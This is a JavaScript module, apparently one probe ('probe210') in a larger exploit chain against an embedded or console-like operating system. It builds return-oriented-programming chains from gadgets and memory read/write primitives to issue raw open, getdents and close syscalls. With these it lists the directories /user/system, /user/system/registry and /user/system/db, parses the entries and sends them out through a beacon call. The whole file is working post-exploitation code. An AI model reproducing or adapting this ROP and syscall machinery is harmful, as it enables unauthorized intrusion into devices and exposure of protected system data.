// probe210 — inventory /user/system (possible plaintext registry/config).
//
//   round 0: list /user/system
//   round 1: list /user/system/registry (if present)
//   round 2: list /user/system/db
const p210_SYS_OPEN = 5;
const p210_SYS_CLOSE = 6;
const p210_SYS_GETDENTS = 0x110;
const p210_O_RDONLY = 0;
const p210_O_DIRECTORY = 0x20000;

globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;

const p210_DIRS = ['/user/system', '/user/system/registry', '/user/system/db'];

let p210_abuf = 0;
let p210_fd = 0;
let p210_dbuf = [];
let p210_count = [];

function p210_u32(addr) {
  return stage_view.getUint32(addr - native_context.stage.backing, true);
}

function p210_qword(text, index) {
  let v = 0n;
  for (let j = 0; j < 8; j++) {
    const c = index + j < text.length ? text.charCodeAt(index + j) : 0;
    v |= BigInt(c) << BigInt(8 * j);
  }
  return v;
}

function p210_write_string_raw(T, addr, text) {
  const words = [];
  for (let i = 0; i < text.length; i += 8) {
    words.push(T.pop_rax, p210_qword(text, i), T.pop_rdi, addr + i, T.store_rax);
  }
  return { raw: words, tag: 'path' };
}

function p210_call(T, rax, args) {
  const regs = [T.pop_rdi, T.pop_rsi, T.pop_rdx, T.pop_rcx, T.pop_r8, T.pop_r9];
  const raw = [T.pop_rax, rax];
  for (let i = 0; i < args.length; i++) raw.push(regs[i], args[i]);
  raw.push(T.syscall_wrapper);
  return raw;
}

function p210_fd_call(T, rax, rest) {
  const raw = [T.pop_rdi, p210_fd, T.mov_rax_ptr_rdi, T.mov_rdi_rax, T.pop_rax, rax];
  for (const word of rest) raw.push(word);
  raw.push(T.syscall_wrapper);
  return raw;
}

function poc_prepare() {
  p210_abuf = malloc(0x100);
  p210_fd = malloc(8);
  for (let i = 0; i < 0x100; i++) write8(p210_abuf + i, 0);
  write64(p210_fd, 0);
  for (let i = 0; i < p210_DIRS.length; i++) {
    p210_dbuf.push(malloc(0x2000));
    p210_count.push(malloc(8));
    for (let j = 0; j < 0x2000; j++) write8(p210_dbuf[i] + j, 0);
    write64(p210_count[i], 0);
  }

  globalThis.PROBE_OUTPUTS = [];
}

function poc_run() {
  const T = native_context.targets;
  const round = globalThis.POC_ROUND;
  const plan = [p210_write_string_raw(T, p210_abuf, p210_DIRS[round])];
  const open_raw = p210_call(T, p210_SYS_OPEN, [p210_abuf, p210_O_RDONLY | p210_O_DIRECTORY]);
  open_raw.push(T.pop_rdi, p210_fd, T.store_rax);
  plan.push({ raw: open_raw, tag: 'open_dir' });
  plan.push({ raw: p210_fd_call(T, p210_SYS_GETDENTS, [T.pop_rsi, p210_dbuf[round], T.pop_rdx, 0x2000]), tag: 'getdents' });
  plan.push({ raw: [T.pop_rdi, p210_count[round], T.store_rax], tag: 'save_count' });
  plan.push({ raw: p210_fd_call(T, p210_SYS_CLOSE, []), tag: 'close_dir' });
  return plan;
}

function p210_parse(dbuf, count) {
  const base = native_context.stage.backing;
  let off = 0;
  let out = '';
  let guard = 0;
  while (off + 8 <= count && guard < 80) {
    const reclen = stage_view.getUint16(dbuf - base + off + 4, true);
    const dtype = stage_view.getUint8(dbuf - base + off + 6);
    const namlen = stage_view.getUint8(dbuf - base + off + 7);
    let name = '';
    for (let i = 0; i < namlen && i < 64; i++) {
      const c = stage_view.getUint8(dbuf - base + off + 8 + i);
      name += c >= 32 && c < 127 ? String.fromCharCode(c) : '?';
    }
    out += name + ':' + dtype + ',';
    if (reclen <= 0) break;
    off += reclen;
    guard++;
  }
  return out;
}

function poc_done() {
  return globalThis.POC_ROUND + 1 >= 3;
}

function poc_finish() {
  let text = '';
  for (let i = 0; i < p210_DIRS.length; i++) {
    const c = p210_u32(p210_count[i]);
    text += `|d${i}=${p210_DIRS[i]}:${c}:${p210_parse(p210_dbuf[i], c)}`;
  }
  beacon('P210', text);
}
